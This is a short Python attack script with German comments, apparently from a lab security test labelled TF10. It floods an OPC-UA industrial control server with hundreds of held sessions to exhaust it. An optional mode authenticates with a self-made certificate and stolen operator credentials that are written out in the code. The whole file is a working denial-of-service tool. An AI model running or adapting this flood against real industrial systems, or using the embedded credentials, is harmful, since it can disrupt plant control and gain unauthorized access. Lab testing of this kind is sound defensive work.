#!/usr/bin/env python3
# TF10 - Angreifer (Kali .20): N OPC-UA-Sitzungen öffnen, HOLD Sekunden halten, dann trennen.
# Aufruf: python3 tf10_flood.py [N=300] [HOLD=60]
import asyncio, os, sys, time, collections
from datetime import datetime, timezone
from asyncua import Client

URL  = "opc.tcp://192.168.56.40:4840/lab/"
N    = int(sys.argv[1]) if len(sys.argv) > 1 else 300
HOLD = int(sys.argv[2]) if len(sys.argv) > 2 else 60
now  = lambda: datetime.now(timezone.utc).strftime("%H:%M:%S")

# HARD=1 -> SignAndEncrypt mit selbst erzeugtem Zertifikat + gestohlene Zugangsdaten "leitstand"
HARD = os.environ.get("HARD") == "1"
SEC  = "Basic256Sha256,SignAndEncrypt,/tmp/atk/client.der,/tmp/atk/client_key.pem"

async def open_one(sem, ok, errs):
    async with sem:
        c = Client(URL, timeout=10)
        try:
            if HARD:
                c.application_uri = "urn:lab:opcua:attacker"
                await c.set_security_string(SEC)
                c.set_user("leitstand"); c.set_password("Leit5tandPass")
            await c.connect(); ok.append(c)
        except Exception as e:
            errs[type(e).__name__ + ":" + str(e)[:50]] += 1

async def main():
    ok, errs = [], collections.Counter()
    sem = asyncio.Semaphore(20)                  # max. 20 Verbindungsaufbauten gleichzeitig
    print(now(), f"FLOOD-START: {N} Sitzungen", flush=True)
    await asyncio.gather(*(open_one(sem, ok, errs) for _ in range(N)))
    print(now(), f"OFFEN: {len(ok)} von {N}, Fehler: {sum(errs.values())}", flush=True)
    for k, v in errs.most_common(): print("   ", v, "x", k)
    await asyncio.sleep(HOLD)
    await asyncio.gather(*(c.disconnect() for c in ok), return_exceptions=True)
    print(now(), "FLOOD-ENDE", flush=True)

asyncio.run(main())
